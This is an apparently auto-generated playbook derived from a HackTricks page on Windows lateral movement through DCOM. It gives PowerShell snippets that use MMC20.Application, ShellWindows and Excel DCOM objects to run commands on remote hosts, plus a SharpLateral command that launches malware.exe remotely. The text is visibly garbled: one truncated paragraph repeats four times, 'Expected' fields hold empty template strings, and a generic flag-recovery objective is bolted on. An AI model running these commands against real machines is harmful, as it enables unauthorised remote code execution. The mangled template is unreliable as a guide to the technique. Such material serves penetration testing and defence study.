# DCOM Exec

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-85E67ECC5CB1C6AC`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/lateral-movement/dcom-exec.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/lateral-movement/dcom-exec.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

For more info about this technique chech the original post from https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/ Distributed Component Object Model (DCOM) objects present an interesting capability for network-based interactions with objects. Microsoft provides comprehensive documentation for both DCOM and Component Object Model (COM), accessible here for DCOM and here for COM.aspx). A list of DCOM applications can be retrieved using the PowerShell command: The COM object, MMC Application Class (MMC20.Application), enables scripting of MMC snap-in operations. Notably, this object contains a ExecuteShellCommand method under Document.ActiveView. More inf

## Concept

For more info about this technique chech the original post from https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/ Distributed Component Object Model (DCOM) objects present an interesting capability for network-based interactions with objects. Microsoft provides comprehensive documentation for both DCOM and Component Object Model (COM), accessible here for DCOM and here for COM.aspx). A list of DCOM applications can be retrieved using the PowerShell command: The COM object, MMC Application Class (MMC20.Application), enables scripting of MMC snap-in operations. Notably, this object contains a ExecuteShellCommand method under Document.ActiveView. More inf

## Objective

Reproduce the documented solution for DCOM Exec and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- MMC20.Application
- MMC20.Application (command 2)
- MMC20.Application (command 3)
- ShellWindows

## Phases

### analysis: MMC20.Application

For more info about this technique chech the original post from https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/ Distributed Component Object Model (DCOM) objects present an interesting capability for network-based interactions with objects. Microsoft provides comprehensive documentation for both DCOM and Component Object Model (COM), accessible here for DCOM and here for COM.aspx). A list of DCOM applications can be retrieved using the PowerShell command

```bash
Get-CimInstance Win32_DCOMApplication
```

**Expected:** [activator]::CreateInstance([type]::GetTypeFromProgID("", ""))

### analysis: MMC20.Application (command 2)

For more info about this technique chech the original post from https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/ Distributed Component Object Model (DCOM) objects present an interesting capability for network-based interactions with objects. Microsoft provides comprehensive documentation for both DCOM and Component Object Model (COM), accessible here for DCOM and here for COM.aspx). A list of DCOM applications can be retrieved using the PowerShell command

```bash
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "{target_ip}"))
$com.Document.ActiveView | Get-Member
```

**Expected:** [activator]::CreateInstance([type]::GetTypeFromProgID("", ""))

### analysis: MMC20.Application (command 3)

For more info about this technique chech the original post from https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/ Distributed Component Object Model (DCOM) objects present an interesting capability for network-based interactions with objects. Microsoft provides comprehensive documentation for both DCOM and Component Object Model (COM), accessible here for DCOM and here for COM.aspx). A list of DCOM applications can be retrieved using the PowerShell command

```bash
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "{target_ip}"))
$com | Get-Member

# Then just run something like:

ls \\{target_ip}\c$\Users
```

**Expected:** [activator]::CreateInstance([type]::GetTypeFromProgID("", ""))

### exploitation: ShellWindows

For ShellWindows, which lacks a ProgID, the .NET methods Type.GetTypeFromCLSID and Activator.CreateInstance facilitate object instantiation using its AppID. This process leverages OleView .NET to retrieve the CLSID for ShellWindows. Once instantiated, interaction is possible through the WindowsShell.Item method, leading to method invocation like Document.Application.ShellExecute. Example PowerShell commands were provided to instantiate the object and execute commands remotely:

```bash
$com = [Type]::GetTypeFromCLSID("", "")
$obj = [System.Activator]::CreateInstance($com)
$item = $obj.Item()
$item.Document.Application.ShellExecute("cmd.exe", "/c calc.exe", "c:\windows\system32", $null, 0)
```

### lateral_movement: Lateral Movement with Excel DCOM Objects

Lateral movement can be achieved by exploiting DCOM Excel objects. For detailed information, it's advisable to read the discussion on leveraging Excel DDE for lateral movement via DCOM at Cybereason's blog. The Empire project provides a PowerShell script, which demonstrates the utilization of Excel for remote code execution (RCE) by manipulating DCOM objects. Below are snippets from the script available on Empire's GitHub repository, showcasing different methods to abuse Excel for RCE:

```bash
# Detection of Office version
elseif ($Method -Match "DetectOffice") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $isx64 = [boolean]$obj.Application.ProductCode[21]
    Write-Host  $(If ($isx64) {"Office x64 detected"} Else {"Office x86 detected"})
}
# Registration of an XLL
elseif ($Method -Match "RegisterXLL") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $obj.Application.RegisterXLL("$DllPath")
}
# Execution of a command via Excel DDE
elseif ($Method -Match "ExcelDDE") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $Obj.DisplayAlerts = $false
    $Obj.DDEInitiate("cmd", "/c $Command")
}
```

### lateral_movement: Automation Tools for Lateral Movement

Two tools are highlighted for automating these techniques: Invoke-DCOM.ps1: A PowerShell script provided by the Empire project that simplifies the invocation of different methods for executing code on remote machines. This script is accessible at the Empire GitHub repository. SharpLateral: A tool designed for executing code remotely, which can be used with the command:

```bash
SharpLateral.exe reddcom HOSTNAME C:\Users\Administrator\Desktop\malware.exe
```

### analysis: Automatic Tools

The Powershell script Invoke-DCOM.ps1 allows to easily invoke all the commented ways to execute code in other machines. You could also use SharpLateral:

```bash
SharpLateral.exe reddcom HOSTNAME C:\Users\Administrator\Desktop\malware.exe
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/lateral-movement/dcom-exec.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/lateral-movement/dcom-exec.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
